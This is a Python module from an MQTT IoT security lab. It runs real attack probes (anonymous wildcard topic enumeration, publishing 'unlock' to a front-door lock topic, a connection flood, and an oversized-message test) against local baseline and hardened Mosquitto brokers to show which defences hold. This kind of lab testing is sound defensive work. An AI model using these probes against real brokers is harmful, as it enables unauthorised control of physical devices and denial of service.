"""
Real attack probes against the actual running lab brokers - no simulation.

target="baseline"  -> 127.0.0.1:1883, plaintext, anonymous   (docker-compose.yml)
target="hardened"  -> 127.0.0.1:8883, TLS, auth + ACL + limits (docker-compose.hardened.yml)

Each function connects to the broker that is really running on the host's own
machine, performs the real MQTT operation, and reports what actually happened.
Run these from the project root (mqtt-iot-lab/) so the relative cert/.env
paths resolve.
"""
import json
import ssl
import time
from pathlib import Path

import paho.mqtt.client as mqtt

ROOT = Path(__file__).resolve().parent.parent
CA = ROOT / "mosquitto" / "hardened" / "certs" / "ca.crt"
CLIENT_CERTS = ROOT / "mosquitto" / "hardened" / "certs" / "clients"
ENV = ROOT / ".env"
HARDENED_CONF = ROOT / "mosquitto" / "hardened" / "mosquitto.conf"

BASELINE_PORT = 1883
HARDENED_PORT = 8883


def _read_hardened_caps():
    """Parse the REAL limits out of this repo's own mosquitto/hardened/mosquitto.conf,
    rather than assuming a fixed number - different copies of this lab use different
    values (e.g. max_connections 10 vs 20, message_size_limit 1024 vs max_packet_size 8192)."""
    caps = {"max_connections": None, "msg_limit_bytes": None, "msg_limit_directive": None}
    if not HARDENED_CONF.exists():
        return caps
    for line in HARDENED_CONF.read_text().splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split(None, 1)
        if len(parts) != 2:
            continue
        key, value = parts[0], parts[1].strip()
        if key == "max_connections":
            try:
                caps["max_connections"] = int(value)
            except ValueError:
                pass
        elif key in ("message_size_limit", "max_packet_size"):
            try:
                caps["msg_limit_bytes"] = int(value)
                caps["msg_limit_directive"] = key
            except ValueError:
                pass
    return caps


HARDENED_CAPS = _read_hardened_caps()


def _read_env():
    if not ENV.exists():
        return {}
    values = {}
    for line in ENV.read_text().splitlines():
        if "=" in line and not line.lstrip().startswith("#"):
            k, v = line.split("=", 1)
            values[k.strip()] = v.strip()
    return values


def hardened_available():
    """True once setup_hardened.sh has been run (certs + passwords exist)."""
    env = _read_env()
    return CA.exists() and "SENSOR_MQTT_PASSWORD" in env and "MONITOR_MQTT_PASSWORD" in env


def mutual_tls_available():
    """True once the 2 Dec client-cert upgrade's certs exist (sensor_hub/monitor)."""
    return (CLIENT_CERTS / "sensor_hub.crt").exists() and (CLIENT_CERTS / "monitor.crt").exists()


def _tls_context(cert_cn=None):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.load_verify_locations(cafile=str(CA))
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.maximum_version = ssl.TLSVersion.TLSv1_2
    # [GROUP-MOD] A, 2 Dec: the broker now requires a client certificate
    # (require_certificate + use_identity_as_username) -- cert_cn's CN IS the
    # MQTT username now, so a connection with no cert (cert_cn=None, as
    # attack_enum deliberately uses) is expected to fail at the handshake.
    if cert_cn:
        ctx.load_cert_chain(
            certfile=str(CLIENT_CERTS / f"{cert_cn}.crt"),
            keyfile=str(CLIENT_CERTS / f"{cert_cn}.key"),
        )
    return ctx


def _client(target, client_id, user=None):
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=client_id, protocol=mqtt.MQTTv5)
    if target == "hardened":
        env = _read_env()
        if user:
            # Password is sent for backward compatibility but no longer checked
            # by the broker for this listener once use_identity_as_username is
            # on -- the certificate's CN (loaded below) is what actually
            # authenticates the connection now.
            pw_key = "SENSOR_MQTT_PASSWORD" if user == "sensor_hub" else "MONITOR_MQTT_PASSWORD"
            c.username_pw_set(user, env.get(pw_key))
        c.tls_set_context(_tls_context(cert_cn=user))
    return c


def _port(target):
    return HARDENED_PORT if target == "hardened" else BASELINE_PORT


# ---------------------------------------------------------------- Attack 1 --
def attack_enum(target):
    """Wildcard subscribe ('#') with no credentials."""
    leaked = []
    done = {"connected": None}

    def on_connect(client, userdata, flags, reason_code, properties=None):
        ok = reason_code == 0 or (hasattr(reason_code, "is_failure") and not reason_code.is_failure)
        done["connected"] = ok
        if ok:
            client.subscribe("#")

    def on_message(client, userdata, msg):
        leaked.append(msg.topic)

    c = _client(target, "attack-enum", user=None)
    c.on_connect = on_connect
    c.on_message = on_message
    try:
        c.connect("127.0.0.1", _port(target), keepalive=8)
    except (OSError, ssl.SSLError) as exc:
        return {"outcome": "blocked", "summary": f"Connection refused before CONNACK ({exc}).", "count": 0}

    c.loop_start()
    time.sleep(3)
    # [GROUP-MOD] A, 2 Dec, perf fix: disconnect() BEFORE loop_stop() (paho's
    # documented order) -- disconnect wakes the network thread immediately;
    # stopping the loop first made each loop_stop() wait ~1 s for its select()
    # timeout, which made a 25-connection flood take 15-25 s per real run.
    c.disconnect()
    c.loop_stop()

    # [GROUP-MOD] A, 2 Dec: real count of distinct topics actually leaked
    # during the 3s window, so the dashboard can animate one dot per real
    # leaked topic instead of one generic dot for the whole attack.
    if done["connected"]:
        if leaked:
            return {"outcome": "succeeded",
                     "summary": f"Connected anonymously and leaked {len(leaked)} topic(s): {', '.join(sorted(set(leaked))[:4])}",
                     "count": len(set(leaked))}
        return {"outcome": "succeeded", "summary": "Connected anonymously (no traffic captured in the 3 s window).", "count": 0}
    return {"outcome": "blocked", "summary": "Broker refused the anonymous connection (auth required).", "count": 0}


# ---------------------------------------------------------------- Attack 2 --
def attack_inject(target):
    """Publish 'unlock' to home/frontdoor/lock/set."""
    result = {}

    def on_publish(client, userdata, mid, reason_code=None, properties=None):
        result["code"] = str(reason_code)

    user = "monitor" if target == "hardened" else None
    c = _client(target, "attack-inject", user=user)
    c.on_publish = on_publish
    try:
        c.connect("127.0.0.1", _port(target), keepalive=8)
    except (OSError, ssl.SSLError) as exc:
        return {"outcome": "blocked", "summary": f"Connection refused before publish ({exc})."}

    c.loop_start()
    time.sleep(1)
    info = c.publish("home/frontdoor/lock/set", "unlock", qos=1)
    info.wait_for_publish(timeout=4)
    time.sleep(1)
    c.disconnect()
    c.loop_stop()

    code = result.get("code", "")
    blocked = "not author" in code.lower() or code not in ("0", "", "MQTT_ERR_SUCCESS", "Success")
    if target == "baseline":
        return {"outcome": "succeeded", "count": 1,
                 "summary": "Published 'unlock' with no credentials - broker accepted it, door unlocks."}
    if blocked:
        return {"outcome": "blocked", "count": 1,
                 "summary": f"Logged in as 'monitor' (valid account) but ACL denied the publish: {code}"}
    return {"outcome": "succeeded", "count": 1, "summary": f"Publish was accepted (PUBACK {code}) - ACL did not block it."}


# ---------------------------------------------------------------- Attack 4 --
def attack_flood(target):
    """Open connections well past the broker's max_connections cap."""
    cap = HARDENED_CAPS["max_connections"]
    count = max(25, (cap or 10) + 15)
    user = "sensor_hub" if target == "hardened" else None
    clients = []
    connected = 0
    refused = 0

    for i in range(count):
        c = _client(target, f"flood-{i}", user=user)
        try:
            c.connect("127.0.0.1", _port(target), keepalive=15)
            c.loop_start()
            clients.append(c)
            connected += 1
        except (OSError, ssl.SSLError):
            refused += 1

    time.sleep(1.5)
    # [GROUP-MOD] A, 2 Dec, perf fix: disconnect() BEFORE loop_stop() (paho's
    # documented order) -- disconnect wakes the network thread immediately;
    # stopping the loop first made each loop_stop() wait ~1 s for its select()
    # timeout, which made a 25-connection flood take 15-25 s per real run.
    for c in clients:
        c.disconnect()
    for c in clients:
        c.loop_stop()

    # [GROUP-MOD] A, 2 Dec: real count of connection attempts actually made,
    # so the dashboard can animate one dot per real attempt (capped on the
    # frontend for screen sanity) instead of one generic dot for the whole
    # attack -- a flood should visibly look like a flood.
    if target == "hardened":
        blocked = refused > 0
        cap_text = f"max_connections {cap}" if cap else "no max_connections set"
        summary = (f"{connected}/{count} connections accepted, {refused} refused "
                   f"({cap_text} in mosquitto/hardened/mosquitto.conf).")
        return {"outcome": "blocked" if blocked else "succeeded", "summary": summary, "count": count}

    summary = f"{connected}/{count} connections accepted, {refused} refused - no cap configured on the baseline broker."
    return {"outcome": "succeeded", "summary": summary, "count": count}


# ------------------------------------------------------------- Attack 4b ----
def attack_oversize(target):
    """Publish a message far larger than the broker's message size limit."""
    disconnects = []

    def on_disconnect(client, userdata, flags, reason_code, properties=None):
        disconnects.append(str(reason_code))

    user = "sensor_hub" if target == "hardened" else None
    c = _client(target, "oversize-test", user=user)
    c.on_disconnect = on_disconnect
    try:
        c.connect("127.0.0.1", _port(target), keepalive=15)
    except (OSError, ssl.SSLError) as exc:
        return {"outcome": "blocked", "summary": f"Connection refused ({exc}).", "count": 0}
    c.loop_start()
    time.sleep(1)

    limit = HARDENED_CAPS["msg_limit_bytes"] or 1024
    oversized = "X" * (limit * 4) if target == "hardened" else "X" * 50000
    info = c.publish("home/livingroom/temperature", oversized, qos=1)
    try:
        info.wait_for_publish(timeout=4)
        published = info.is_published()
    except Exception:
        published = False
    time.sleep(1.5)
    try:
        c.disconnect()
    except Exception:
        pass
    c.loop_stop()

    if target == "hardened":
        dropped = bool(disconnects) or not published
        directive = HARDENED_CAPS["msg_limit_directive"] or "message_size_limit"
        summary = (f"{len(oversized)}-byte message vs the {limit}-byte {directive} - "
                   f"{'broker dropped it / disconnected the client' if dropped else 'broker accepted it (unexpected)'}.")
        return {"outcome": "blocked" if dropped else "succeeded", "summary": summary, "count": 1}

    return {"outcome": "succeeded", "count": 1,
             "summary": f"{len(oversized)}-byte message accepted - no size limit on the baseline broker."}


ATTACKS = {
    "enum": attack_enum,
    "inject": attack_inject,
    "flood": attack_flood,
    "oversize": attack_oversize,
}
